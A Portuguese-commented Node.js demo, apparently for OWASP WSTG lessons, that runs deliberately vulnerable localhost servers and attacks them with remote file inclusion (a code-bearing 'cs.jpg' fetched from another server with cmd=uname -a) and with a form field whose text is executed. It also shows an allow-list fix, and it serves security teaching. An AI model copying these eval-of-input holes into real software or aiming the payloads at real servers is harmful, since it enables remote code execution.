// Mecanismos dos vídeos 41a e 41b: inclusão de arquivo remota e texto digitado que é executado. Roda de verdade, só em 127.0.0.1
// (node demos/wstg-41.mjs). O "código" é JavaScript no lugar de PHP/ASP, e o comando é uma função inofensiva, não o sistema real.
import http from 'node:http';
const comando = (c) => (c === 'uname -a' ? '[nome do sistema do servidor]' : `[rodou: ${c}]`);
const ligar = (f) => new Promise((ok) => { const s = http.createServer(async (q, r) => { let c = ''; for await (const x of q) c += x; r.end(await f(new URL(q.url, 'http://x'), c)); }); s.listen(0, '127.0.0.1', () => ok([s, `http://127.0.0.1:${s.address().port}`])); });
const executar = (codigo, params) => Function('params', 'comando', codigo)(params, comando);
const LOJA = { status: 'return "Tudo funcionando"', precos: 'return "arquivo interno"' };
const [fora, urlFora] = await ligar(() => 'return "código de fora: " + comando(params.get("cmd"))');       // cs.jpg: nome de imagem, conteúdo de código
for (const lista of [null, ['status']]) {
  const [s, url] = await ligar(async (u) => {
    const pin = u.searchParams.get('pin');
    if (lista && !lista.includes(pin)) return 'recusado';
    return executar(pin.startsWith('http') ? await (await fetch(pin)).text() : LOJA[pin], u.searchParams);
  });
  console.log(lista ? '## Com lista de arquivos permitidos' : '## Sem lista');
  for (const q of ['pin=status', `pin=${urlFora}/packx1/cs.jpg?&cmd=uname%20-a`, 'pin=precos']) console.log(`${q.replace(urlFora, 'http://outro-servidor')} => ${await (await fetch(`${url}/uptime?${q}`)).text()}`);
  s.close();
}
let dataTxt = '';
const [form, urlForm] = await ligar((u, corpo) => { dataTxt = new URLSearchParams(corpo).get('Data'); try { return String(executar(dataTxt, null)); } catch { return 'texto comum: não é código válido'; } });
console.log('## Campo Data gravado em data.txt e executado');
for (const d of ['Bom dia, loja', 'return comando("listar arquivos")']) console.log(`Data=${d} => ${await (await fetch(urlForm, { method: 'POST', body: new URLSearchParams({ Data: d }) })).text()}`);
form.close(); fora.close();
